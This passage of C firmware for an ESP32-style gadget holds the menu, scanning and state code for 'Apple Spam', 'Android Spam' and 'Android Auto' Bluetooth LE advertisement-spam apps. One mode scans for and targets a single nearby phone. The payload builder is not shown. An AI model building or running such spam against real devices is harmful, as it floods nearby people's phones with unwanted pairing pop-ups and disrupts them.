    if (s_scanning) {
        ble_gap_disc_cancel();
        s_scanning = false;
        s_scan_done = true;
    }
    s_scan_pending = false;
    start_spam(BLE_MODE_IPHONE, true, &addr);
}

static void ble_enter(void)
{
    s_view = BLE_VIEW_MENU;
    s_menu_sel = 0;
    s_menu_top = 0;
    s_paused = false;
    s_init_failed = false;
    s_count = 0;
    s_errors = 0;
    s_name[0] = '\0';
    s_phase = 0;
    s_last_draw_ms = 0;
    s_scanning = false;
    s_scan_done = false;
    s_scan_pending = false;
    s_targeted = false;
    s_target_valid = false;
    portENTER_CRITICAL(&s_mux);
    s_cand_count = 0;
    portEXIT_CRITICAL(&s_mux);

    if (!ble_stack_start()) {
        s_init_failed = true;
    }
    draw_menu();
}

static void on_leave(void)
{
    s_scan_pending = false;
    if (s_scanning) {
        ble_gap_disc_cancel();
        s_scanning = false;
        s_scan_done = true;
    }
    s_run = false;
    for (int i = 0; i < 100 && s_task; i++) {
        vTaskDelay(pdMS_TO_TICKS(10));
    }
    if (s_task) {
        ESP_LOGW(TAG, "spam task did not stop");
    }
    if (s_ble_ready) {
        ble_gap_adv_stop();
        ble_gap_wl_set(NULL, 0);
        ble_gap_adv_rsp_set_data(NULL, 0);
    }
    s_targeted = false;
    s_target_valid = false;
    s_view = BLE_VIEW_MENU;
}

static void on_event(btn_event_t evt)
{
    if (s_view == BLE_VIEW_MENU) {
        if (s_init_failed) {
            return;
        }
        if (evt == BTN_EVT_UP) {
            s_menu_sel = (s_menu_sel + BLE_MENU_ITEMS - 1) % BLE_MENU_ITEMS;
            draw_menu();
        } else if (evt == BTN_EVT_DOWN) {
            s_menu_sel = (s_menu_sel + 1) % BLE_MENU_ITEMS;
            draw_menu();
        } else if (evt == BTN_EVT_SELECT) {
            if (s_menu_sel == 0) {
                start_spam(BLE_MODE_APPLE, false, NULL);
            } else if (s_menu_sel == 1) {
                start_spam(BLE_MODE_IPHONE, false, NULL);
            } else {
                start_pick();
            }
        }
        return;
    }

    if (s_view == BLE_VIEW_PICK) {
        int count;
        portENTER_CRITICAL(&s_mux);
        count = s_cand_count;
        portEXIT_CRITICAL(&s_mux);
        if (evt == BTN_EVT_UP && count > 0) {
            s_pick_sel = (s_pick_sel + count - 1) % count;
            draw_pick();
        } else if (evt == BTN_EVT_DOWN && count > 0) {
            s_pick_sel = (s_pick_sel + 1) % count;
            draw_pick();
        } else if (evt == BTN_EVT_SELECT) {
            pick_selected();
        }
        return;
    }

    if (evt == BTN_EVT_SELECT) {
        s_paused = !s_paused;
        s_phase = 0;
        draw_status();
    }
}

static void on_tick(void)
{
    int64_t now_ms = esp_timer_get_time() / 1000;

    if (s_view == BLE_VIEW_MENU) {
        return;
    }
    if (s_view == BLE_VIEW_PICK) {
        if (s_scan_pending && s_ble_ready) {
            begin_scan();
        }
        if (now_ms - s_last_draw_ms >= 200) {
            s_last_draw_ms = now_ms;
            draw_pick();
        }
        return;
    }
    if (now_ms - s_last_draw_ms >= 150) {
        s_last_draw_ms = now_ms;
        s_phase++;
        draw_status();
    }
}

static void android_enter(void)
{
    s_menu_sel = 0;
    s_menu_top = 0;
    s_paused = false;
    s_init_failed = false;
    s_count = 0;
    s_errors = 0;
    s_name[0] = '\0';
    s_phase = 0;
    s_last_draw_ms = 0;
    s_targeted = false;
    s_target_valid = false;
    if (!ble_stack_start()) {
        s_init_failed = true;
    }
    start_spam(BLE_MODE_ANDROID, false, NULL);
}

static void auto_enter(void)
{
    s_menu_sel = 0;
    s_menu_top = 0;
    s_paused = false;
    s_init_failed = false;
    s_count = 0;
    s_errors = 0;
    s_name[0] = '\0';
    s_phase = 0;
    s_last_draw_ms = 0;
    s_targeted = false;
    s_target_valid = false;
    if (!ble_stack_start()) {
        s_init_failed = true;
    }
    start_spam(BLE_MODE_AUTO, false, NULL);
}

const app_t app_ble_spam = {
    .name = "Apple Spam",
    .enter = ble_enter,
    .leave = on_leave,
    .event = on_event,
    .tick = on_tick,
};

const app_t app_ble_android = {
    .name = "Android Spam",
    .enter = android_enter,
    .leave = on_leave,
    .event = on_event,
    .tick = on_tick,
};

const app_t app_ble_auto = {
    .name = "Android Auto",
    .enter = auto_enter,
    .leave = on_leave,
    .event = on_event,
    .tick = on_tick,
};
